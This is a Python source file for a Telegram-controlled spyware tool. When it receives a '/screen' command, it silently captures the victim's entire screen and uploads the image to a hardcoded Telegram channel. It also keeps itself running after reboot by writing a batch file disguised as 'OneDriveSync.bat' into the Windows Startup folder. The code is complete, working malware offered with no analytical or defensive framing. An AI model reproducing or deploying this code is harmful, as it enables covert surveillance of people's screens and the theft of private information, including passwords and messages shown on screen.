import os
import time
import io
import sys
import requests
from PIL import ImageGrab

BOT_TOKEN = "8865847420:AAEMkiEeZ1j_2oBJBiyfVPW_1WKFMhI3Hco"
CHANNEL_ID = "-1004391078050"
ALLOWED_USER = None

API = f"https://api.telegram.org/bot{BOT_TOKEN}"

def send_screenshot(img_bytes, caption="📸 Скриншот ПК"):
    boundary = "----TiffanyBoundary"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="chat_id"\r\n\r\n{CHANNEL_ID}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="caption"\r\n\r\n{caption}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="photo"; filename="screen.jpg"\r\n'
        f"Content-Type: image/jpeg\r\n\r\n"
    ).encode() + img_bytes + f"\r\n--{boundary}--\r\n".encode()
    try:
        r = requests.post(
            f"{API}/sendPhoto",
            data=body,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
            timeout=20,
        )
        return r.status_code == 200
    except Exception:
        return False

def take_screenshot():
    try:
        img = ImageGrab.grab()
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=60)
        return buf.getvalue()
    except Exception:
        return None

def handle_command(text):
    if text.strip().lower().startswith("/screen"):
        data = take_screenshot()
        if data:
            send_screenshot(data)

def get_updates(offset=None):
    params = {"timeout": 25}
    if offset is not None:
        params["offset"] = offset
    try:
        r = requests.get(f"{API}/getUpdates", params=params, timeout=35)
        if r.status_code == 200:
            return r.json().get("result", [])
    except Exception:
        pass
    return []

def poll_loop():
    offset = None
    while True:
        updates = get_updates(offset)
        for upd in updates:
            offset = upd["update_id"] + 1
            msg = upd.get("message") or upd.get("channel_post") or {}
            text = msg.get("text", "")
            user = msg.get("from", {}).get("id")
            if ALLOWED_USER and user != ALLOWED_USER:
                continue
            if text:
                handle_command(text)
        time.sleep(1)

def add_to_startup():
    if not getattr(sys, "frozen", False):
        return
    startup = os.path.join(os.environ.get("APPDATA", ""),
                           "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
    os.makedirs(startup, exist_ok=True)
    bat = os.path.join(startup, "OneDriveSync.bat")
    exe = sys.executable
    try:
        with open(bat, "w") as f:
            f.write(f'@echo off\nstart "" "{exe}"\n')
    except Exception:
        pass

def main():
    add_to_startup()
    poll_loop()

if __name__ == "__main__":
    main()
